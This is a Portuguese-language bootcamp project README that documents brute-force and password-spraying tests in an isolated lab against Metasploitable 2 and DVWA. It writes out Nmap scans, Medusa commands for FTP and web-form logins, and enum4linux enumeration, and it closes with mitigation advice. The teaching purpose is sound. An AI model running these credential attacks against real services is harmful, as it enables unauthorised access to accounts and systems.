# Projeto  Bootcamp Santander Cibersegurança do Zero à Prática
# Projeto parte do Bootcamp Santander Cibersegurança do Zero à Prática,
# Objetivo de simular cenários de testes de força bruta em ambiente controlado, propor medidas técnicas de mitigação e defesa.

--------------------------

## 1. Objetivos do Projeto

- Entender  o funcionamento de ataques de força bruta e *password spraying* em diferentes protocolos (FTP, HTTP/Formulário Web e SMB).
- Configurar e utilizar um laboratório isolado de testes com "Kali Linux e Metasploitable 2"
- Utilizar "Nmap", "Enum4linux" e "Medusa" para reconhecimento, enumeração e auditoria de credenciais.
- Propor contramedidas para proteger serviços contra tentativas automatizadas de autenticação.

--------------------------

## 2. Arquitetura do Ambiente de Laboratório

- Virtualizador: Oracle VirtualBox (rede interna isolada `Host-Only`)
- Máquina Atacante: Kali Linux - IP: 192.168.56.102
- Máquina Alvo: Metasploitable 2 - IP: 192.168.56.101
- Aplicação Web Vulnerável: DVWA (Damn Vulnerable Web Application)
- Ferramentas Utilizadas: Nmap, Medusa, enum4linux e ftp

--------------------------

## 3. Estrutura do Repositório

|--- README.txt                  # Documentação completa do projeto
|----- wordlists/
|     |------ users.txt            # Lista de usuários utilizada nos testes
|     |------ passwords.txt        # Lista de senhas utilizada nos testes
|----- images/                      # Capturas de telas dos testes (prints)


--------------------------

## 4. Preparação e Reconhecimento

### 4.1. Identificando Equipamentos (Vms)

- Verificando qual IP máquina Metasploitable

ip -4 a
192.168.56.101


- Verificando qual IP Máquina Kali

ip -a 4
192.168.56.103


-  Verificando se máquina alvo está ao alcance
ping -c 4 192.168.56.101


### 4.2. Criação das Wordlists

Foram criadas listas personalizadas para validar o comportamento dos serviços:
- Usuários: arquivo users.txt: msfadmin, admin, root
- Passwords: pass.txt: 123456, password, nqwerty, msfadmin


### 4.3. Varredura das Portas e Serviços com Nmap

nmap -sV -p 21,80,139,445 192.168.56.101

Serviços identificados:

Porta 21 (FTP): vsftpd 2.3.4
Porta 80 (HTTP): Apache httpd (DVWA)
Portas 139 / 445 (SMB): Samba smbd



## 5. Cenários de Teste Executados
Cenário 1: Força Bruta em Serviço FTP (Porta 21)

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

Sucess: 
User: msfadmin 
Password: msfadmin

- Resultado: Credenciais Validadas e identificado e acesso validado via cliente FTP


## 6. Automação em Formulário Web — DVWA (Porta 80)


Acessado o site http://192.168.56.101/dvwa/login.php

Ativado modo Desenvolvedor (Pressionando dentro navegador o conjunto de teclas: FN+F12); selecionado o menu Network
Feito teste de login, coletando os parâmetros esperados pela homepage: username, password, Login, quando incorreto retornando a mensagem: Login Failed

Usando Medusa para Simular Acessos

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \ -m PAGE:'/dvwa/login.php' \ -m FORM:'username=^USER^&password=^PASS^&Login=Login' \ -m 'FAIL=Login failed' -t 6

- Resultado: Automação validou o comportamento da aplicação sem limite de requisições nem bloqueio de sessão.



## 7. Enumeração e Password Spraying em SMB (Porta 445)

Enumeração e Password Spraying em SMB (Porta 445)
Enumeração de contas locais via enum4linux -U 192.168.56.102.

Execução de password spraying (uma senha testada contra múltiplos usuários)


## 8. Medidas de Recomendadas de Mitigação

- Geral: Usar senhas fortes (sem repetir entre contas), ativar MFA sempre que for possível e acompanhar os registros de falhas de acessos.
- FTP (porta 21): Trocar o FTP comum por SFTP ou FTPS para não enviar senhas em texto aberto, além de bloquear IPs com muitas tentativas erradas.
- Aplicação web (DVWA / porta 80): Limitar a quantidade de vezes que o mesmo IP pode tentar logar em um curto tempo e usar confirmação por CAPTCHA ou bloqueio temporário após falhas repetidas.
- SMB (portas 139 e 445): Evitar que a rede exponha nomes de usuários sem autenticação, restringir o acesso por firewall e configurar alertas para tentativas suspeitas de acesso.


